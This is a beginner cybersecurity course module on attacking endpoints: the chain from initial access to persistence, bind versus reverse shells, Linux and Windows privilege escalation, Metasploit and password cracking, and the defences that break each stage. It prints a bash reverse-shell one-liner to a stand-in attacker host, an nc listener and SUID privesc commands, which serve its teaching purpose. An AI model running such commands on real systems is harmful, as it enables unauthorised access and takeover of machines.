# Attacking Endpoints

Course: SEC-100 (Cybersecurity Essentials) · Module 20 · Level 100 (OSCC-SEC)
Previous: Understanding Web Attacks · Next: Defense Evasion

Module 18 taught you to *map* a target and Module 19 turned web findings into web attacks. This module
widens the lens to the **endpoint itself** — the laptops, workstations and servers that run an
organisation's operating systems. It answers one question: once an attacker can reach a host, how do
they go from *outside* to *administrator*? You will learn the shape of that journey — initial access,
code execution, a foothold shell, privilege escalation and persistence — at an **awareness level**.
This is a level-100 overview: enough to recognise each step, name the common techniques, and (crucially)
understand how defenders break the chain. The deep, hands-on exploitation craft lives in PEN-200 (OSCP)
and PEN-300 (OSEP); this module points you at it without pretending to replace it.

> **Read this before you run anything.** Every technique below is destructive or illegal when used on a
> system you do not own or lack **explicit written authorisation** to test. Gaining access to, or
> escalating privileges on, someone else's computer is a criminal offence in most jurisdictions (e.g.
> the US Computer Fraud and Abuse Act, the UK Computer Misuse Act). Everything in this module is for
> **your own lab only** — the local Docker container you build here, local VMs, or software you are
> licensed to test. The lab publishes no ports and talks to nothing outside your machine. "Authorised
> targets only" is the rule, not a footnote.

## Learning objectives

By the end of this module you should be able to:

1. Define what an **endpoint** is and explain why endpoints are such a common and valuable target.
2. Describe the **host attack flow** — initial access → execution → foothold → privilege escalation →
   persistence — and map each stage to its purpose and to MITRE ATT&CK tactics.
3. Explain, conceptually, the common **initial-access** routes: exploiting a vulnerable service,
   phishing / malicious documents, and weak or default credentials.
4. Distinguish a **bind shell** from a **reverse shell** and explain why attackers usually prefer a
   reverse shell.
5. Recognise the classic **Linux** (SUID, sudo misconfig, cron, weak file permissions) and **Windows**
   (service misconfig, unquoted service paths, token/UAC concepts) local privilege-escalation vectors.
6. Describe the role of **exploits** and **Metasploit**, and the basics of **credential reuse and
   password attacks**, at an awareness level.
7. List the **detections and mitigations** that break each stage of the chain.

## Background

### What is an "endpoint", and why attack it?

An **endpoint** is any device that sits at the "end" of a network connection and runs an operating
system a person or service uses directly: desktops, laptops, servers, virtual machines, point-of-sale
terminals, and increasingly phones and IoT devices. Contrast this with network *infrastructure*
(routers, switches, firewalls) that moves traffic between endpoints.

Endpoints are the attacker's favourite target for simple reasons:

- **They hold the goods.** Credentials cached in memory, documents on disk, browser sessions, SSH keys,
  cloud tokens — the things an attacker actually wants live on endpoints, not on the wire.
- **They run a lot of software.** Every installed application, service and driver is attack surface.
  More code means more bugs and more misconfiguration.
- **People use them.** A human at a keyboard can be phished into clicking a link or opening a document,
  giving the attacker a way in that no firewall rule blocks.
- **They are a pivot point.** One compromised workstation is a foothold inside the network from which an
  attacker can reach other hosts (lateral movement — covered more in later courses).

### The host attack flow

Compromising an endpoint is not one action; it is a short chain of stages. Breaking the chain at *any*
link stops the attack, which is why defenders think in these terms too.

```
   ┌──────────────┐   ┌───────────┐   ┌──────────┐   ┌───────────────────┐   ┌──────────────┐
   │   INITIAL    │ → │ EXECUTION │ → │ FOOTHOLD │ → │     PRIVILEGE     │ → │ PERSISTENCE  │
   │   ACCESS     │   │ (run code)│   │  (shell) │   │    ESCALATION     │   │ (stay in)    │
   └──────────────┘   └───────────┘   └──────────┘   └───────────────────┘   └──────────────┘
    vuln service        exploit/        bind or         low-priv user            autorun,
    phishing / doc      payload         reverse         → root / SYSTEM          service,
    weak/default creds  runs            shell                                    scheduled task
```

Mapped to **MITRE ATT&CK** tactics: Initial Access (TA0001), Execution (TA0002), Privilege Escalation
(TA0004), Persistence (TA0003). Attackers often loop — escalate, then use new privileges to move again.

### A note on the mindset

An attacker almost never finds a single magic exploit that does everything. They find a *small* opening
(a low-privilege shell), then **enumerate** patiently — what user am I? what can I run? what is
misconfigured? — and chain several small weaknesses into full control. The discipline you learned in
Module 18 (methodical enumeration) is exactly the skill that turns a foothold into root. Most real
privilege escalation is *configuration* review, not exploit development.

## Technique walkthroughs

> These walkthroughs are **conceptual at level 100**. Commands are shown so you recognise them; the
> hands-on practice you perform is the safe, self-contained privesc puzzle in `lab/`. Do not run these
> techniques anywhere but your own lab.

### 1. Initial access — getting the first command to run

There are three routes you must be able to recognise.

**Exploiting a vulnerable service.** A network-facing service (a web server, an SMB share, a database)
runs code that has a bug. A crafted request makes the service do something it should not — in the worst
case, run the attacker's code. The attacker finds the service and its version during recon (Module 18),
looks up known vulnerabilities (a **CVE**), and uses a matching exploit. *Awareness point:* the single
most common reason this works is **missing patches** — the fix existed but was not applied.

**Phishing and malicious documents (conceptual).** Instead of attacking a service, attack the *person*.
A convincing email carries a link or an attachment — an Office document with a macro, a PDF, a script —
that runs attacker code when opened. The user, not a software bug, is the vulnerability. (Social
engineering gets a full module later in SEC-100; here just note it as a top initial-access route.)

**Weak or default credentials.** The least glamorous and most common route of all: the service is fine
and fully patched, but it accepts `admin/admin`, a vendor default password, or a password the attacker
guessed or reused from a breach. No exploit required — just a valid login. Default credentials on
management interfaces, databases and IoT devices remain one of the most reliable ways into a network.

### 2. Execution and the foothold shell

Initial access gives you the ability to run *a* command. You usually want an **interactive shell** — a
command prompt on the target you can type into. Two shapes exist:

```
   BIND SHELL                              REVERSE SHELL
   target opens a port and waits           target connects OUT to the attacker
   ┌────────┐      connect       ┌────────┐   ┌────────┐   connect   ┌────────┐
   │attacker│ ───────────────▶   │ target │   │ target │ ─────────▶  │attacker│
   │        │   (to target:4444) │ :4444  │   │        │ (to atk:4444)│ listens │
   └────────┘                    └────────┘   └────────┘             └────────┘
   needs target port reachable               works through outbound-only firewalls
   (inbound firewall usually blocks it)      (why attackers prefer it)
```

- A **bind shell** makes the *target* listen on a port; the attacker connects *in*. Simple, but a
  decent firewall blocks unsolicited inbound connections, so it often fails.
- A **reverse shell** makes the *target* connect *out* to a listener the attacker runs. Because most
  networks allow outbound traffic freely, this usually works — which is why reverse shells dominate.

A classic reverse-shell one-liner (bash) looks like
`bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1`, with the attacker running a listener such as
`nc -lvnp 4444`. You will catch one of these **locally, container-to-host,** in the lab.

### 3. Privilege escalation on Linux

A foothold is almost always as a *low-privilege* user. Privilege escalation ("privesc") turns that into
`root`. The awareness-level vectors to know:

- **SUID/SGID binaries.** A file with the SUID bit set runs with the *owner's* privileges, not the
  caller's. A SUID-root binary that can read files, write files, or spawn a shell hands you root. Find
  them with `find / -perm -4000 -type f 2>/dev/null`. The reference site **GTFOBins** documents how a
  given binary (e.g. `find`, `vim`, `cp`) can be abused when it is SUID.
- **sudo misconfiguration.** `sudo -l` lists what the current user may run as root. If that list
  includes a program that can execute other commands (an editor, `find`, `awk`, `less`, an interpreter),
  the user can pivot it into a root shell — again, GTFOBins catalogues the exact syntax.
- **Writable cron jobs / scripts.** A task scheduled by `cron` runs as its owner, often root. If the
  *script* it runs (or a directory in its path) is writable by a low-privilege user, that user can edit
  the script and have root run their code at the next tick. Look in `/etc/crontab` and `/etc/cron.*`.
- **Weak file permissions.** World-writable sensitive files, readable credential files, a writable
  `/etc/passwd`, or a private key left group-readable — any of these can be the whole ballgame.
- **Kernel exploits.** An unpatched kernel may have a local privesc CVE. Powerful but noisy and risky
  (can crash the host); real testers try configuration vectors first.

The method is always the same: **enumerate** (who am I, what can I run, what is misconfigured — tools
like `LinPEAS` automate the sweep), **spot** the one weak link, **exploit** it to a root shell, then
read the thing only root can read.

### 4. Privilege escalation on Windows (awareness)

Windows has its own equivalents. You should recognise the names, not master them yet:

- **Service misconfigurations.** A Windows *service* runs as a privileged account (often `SYSTEM`). If a
  low-privilege user can modify the service's binary, or the service's binary path points at a file they
  can overwrite, they get code execution as `SYSTEM`.
- **Unquoted service paths.** If a service's path is `C:\Program Files\My App\svc.exe` and is stored
  *without quotes*, Windows tries `C:\Program.exe` first. A user who can write `C:\Program.exe` hijacks
  the service. A small bug, a complete compromise.
- **Access tokens.** Windows attaches a *token* (your identity and privileges) to each process. Certain
  privileges (e.g. `SeImpersonatePrivilege`) let a process impersonate a more powerful token — the
  family of "Potato" techniques abuses this to reach `SYSTEM`.
- **UAC (User Account Control).** UAC is the prompt that asks you to confirm an administrative action.
  It is a *convenience boundary*, not a hard security boundary — "UAC bypass" techniques let code
  elevate from a filtered admin token to full admin without a prompt. Awareness point: being a local
  admin and being fully elevated are not the same thing.

Enumeration is still the game — tools such as `winPEAS` and `PowerUp` sweep for these conditions.

### 5. Exploits and Metasploit (awareness)

An **exploit** is code that turns a vulnerability into an effect (a crash, a file read, code execution).
A **payload** is what runs *after* the exploit lands — commonly a reverse shell or Meterpreter.
**Metasploit Framework** is the best-known open-source toolkit that bundles thousands of exploits and
payloads behind a common interface (`msfconsole`): you pick a module, set options (`RHOSTS`, `LHOST`),
and run it. It is a force-multiplier and a great *learning* tool, but note two honest limits: (a) on a
real engagement, misusing an exploit can crash the target, so authorisation and care matter; and (b)
knowing *which* exploit to use and *why* it works — the recon and analysis — is the actual skill;
Metasploit just automates the delivery. PEN-200 teaches this properly, including building exploits by
hand so you are not dependent on a framework.

### 6. Credential reuse and password attacks (intro)

Credentials are the currency of endpoint attacks. Three ideas to carry forward:

- **Password attacks.** *Online* attacks guess passwords against a live service (slow, noisy, lockout
  risk); *offline* attacks crack captured password **hashes** with tools like `hashcat` or `john`
  (fast, no lockout, but you need the hashes first — often obtained *after* a foothold). Dictionary and
  brute-force are the two broad strategies; a good wordlist beats raw brute force almost every time.
- **Credential reuse.** People and admins reuse passwords across systems. A password cracked or dumped
  on one host is tried everywhere — this is how one compromised endpoint becomes many ("password spray"
  and "pass-the-hash" are the named techniques you will meet later).
- **Where credentials hide on an endpoint.** Config files, scripts with embedded passwords, browser
  stores, memory (e.g. Windows LSASS), SSH keys, and shell history. Part of post-foothold enumeration is
  simply *looking* for credentials to reuse.

## Tools reference

Awareness-level; you use only the enumeration tools in the lab. Everything else is "recognise the name".

| Tool / command | What it does | One-line example |
|---|---|---|
| `id` / `whoami` | Show the current user and groups — always your first question | `id` |
| `sudo -l` | List what the current user may run via sudo (privesc goldmine) | `sudo -l` |
| `find ... -perm -4000` | Locate SUID binaries | `find / -perm -4000 -type f 2>/dev/null` |
| `ls -la`, `getcap` | Inspect file permissions / Linux capabilities | `ls -la /etc/crontab` |
| `crontab -l`, `/etc/cron.*` | Find scheduled jobs and the scripts they run | `cat /etc/crontab` |
| GTFOBins (reference) | How a Unix binary can be abused to break out / escalate | (web reference) |
| LinPEAS / winPEAS | Automated local-privesc enumeration scripts | `./linpeas.sh` |
| `nc` (netcat) | Open or listen on TCP ports; catch a reverse shell | `nc -lvnp 4444` |
| `/dev/tcp` (bash) | Bash built-in used to build a reverse shell without netcat | `bash -i >& /dev/tcp/HOST/4444 0>&1` |
| Metasploit (`msfconsole`) | Exploit + payload framework (awareness) | `msfconsole -q` |
| `hashcat` / `john` | Offline password-hash cracking (awareness) | `hashcat -m 1800 hashes wordlist` |

## Common pitfalls

- **Skipping enumeration.** Beginners hunt for a kernel exploit and miss the `sudo -l` line that hands
  them root in one command. Enumerate fully *before* exploiting.
- **Confusing bind and reverse shells.** If your shell "won't connect", you probably chose the direction
  the firewall blocks. Reverse (target → attacker) is the usual winner.
- **Forgetting `-p` / losing privileges.** Many shells drop elevated privileges on launch; a SUID escape
  often needs the shell started with `-p` (e.g. `/bin/sh -p`) to *keep* the effective UID.
- **Treating "local admin" as "done" on Windows.** UAC filtering and token boundaries mean you may still
  need to elevate — admin is not automatically `SYSTEM`.
- **Running exploits blind.** Firing an exploit you do not understand can crash the target. On real
  engagements that is an outage you caused — know what the module does first.
- **Working out of scope.** The biggest pitfall of all: attacking anything you are not explicitly
  authorised to test. Stay in your lab.

## Detection and mitigation

Defence works by **breaking the chain** — every stage below has a counter, and you only need to break
*one* link to stop the attack. This is the half of the module a SOC analyst or sysadmin cares about most.

**Patch, and reduce attack surface (stops initial access via vulnerable services).**
Timely patching removes the known-CVE exploits attackers reach for first. Remove or disable services you
do not need — software that is not running cannot be exploited. (Ties back to Module 26, Vulnerability
Management.)

**Least privilege (stops and contains privilege escalation).**
Users and services should run with the minimum rights they need. Audit and remove SUID bits that are not
required (`find / -perm -4000`), keep `sudo` rules tight and never grant `sudo` on shell-capable binaries
(no `NOPASSWD` on editors, `find`, `awk`, interpreters). On Windows, run services under low-privilege
accounts, quote every service path, and remove dangerous privileges from ordinary users. Fix file
permissions so cron scripts and credential files are not writable/readable by the wrong people.

**Credential hygiene (stops weak-cred access and credential reuse).**
Enforce strong, unique passwords and kill default credentials on every device and service. Use
multi-factor authentication so a stolen password alone is not enough. Do not embed passwords in scripts
or config; use a secrets manager. Rotate and monitor privileged accounts.

**Application allowlisting / control (stops execution of attacker payloads).**
Allow only known-good applications and scripts to run (e.g. AppLocker / WDAC on Windows, allowlisting on
Linux). Disable Office macros from the internet to blunt malicious documents. If the payload cannot
execute, the foothold never forms.

**EDR, logging and monitoring (detects the whole chain).**
Endpoint Detection and Response (EDR) and good logging catch the behaviours above: a reverse-shell
process spawning `/bin/sh` with a network socket, `sudo` used on an odd binary, a service binary being
replaced, new scheduled tasks or autoruns appearing, mass authentication failures (password spraying).
Ship these logs to a SOC (Module 24) so detections fire. Alert on new persistence mechanisms especially —
they are the attacker's attempt to survive a reboot and are a high-signal tell.

**Harden against persistence.**
Baseline and monitor autostart locations (services, scheduled tasks, cron, startup folders, systemd
units). An unexpected new entry there is one of the clearest signs an endpoint is compromised.

## Key takeaways

- An **endpoint** is a device running an OS that users or services touch directly; it is the attacker's
  prime target because it holds credentials and data and can be pivoted from.
- Endpoint compromise follows a **chain**: initial access → execution → foothold shell → privilege
  escalation → persistence. Defenders win by breaking any one link.
- **Initial access** comes mainly from vulnerable (unpatched) services, phishing/malicious documents,
  and weak/default credentials.
- A **reverse shell** (target connects out to the attacker) beats a **bind shell** because outbound
  traffic is usually allowed.
- **Privilege escalation is mostly enumeration + misconfiguration**, not exploit wizardry: SUID, sudo
  rules, writable cron, and weak permissions on Linux; services, unquoted paths, tokens and UAC on
  Windows.
- **Metasploit** automates exploit + payload delivery, but choosing and understanding the exploit is the
  real skill — learn the depth in PEN-200/PEN-300.
- **Credentials** are currency: crack them offline, reuse them widely, and hunt for them after a
  foothold. Hygiene and MFA break this.
- The defensive core is **patch, least privilege, credential hygiene, allowlisting, and EDR/logging.**

## Further reading

- MITRE ATT&CK tactics: Initial Access (TA0001), Execution (TA0002), Persistence (TA0003), Privilege
  Escalation (TA0004) — <https://attack.mitre.org/>
- GTFOBins (Unix binaries abused for privesc/breakout) — <https://gtfobins.github.io/>
- LOLBAS (living-off-the-land binaries on Windows) — <https://lolbas-project.github.io/>
- `sudoers` manual (`man 5 sudoers`) and the `find`/`setuid` man pages.
- Microsoft — User Account Control and Windows service security documentation — <https://learn.microsoft.com/>
- NIST SP 800-123, *Guide to General Server Security* — <https://csrc.nist.gov/>
- OWASP — Password Storage and Credential Stuffing Prevention cheat sheets — <https://cheatsheetseries.owasp.org/>
- OffSec PEN-200 (OSCP) course page, for the in-depth exploitation this module only introduces —
  <https://www.offsec.com/courses/pen-200/>
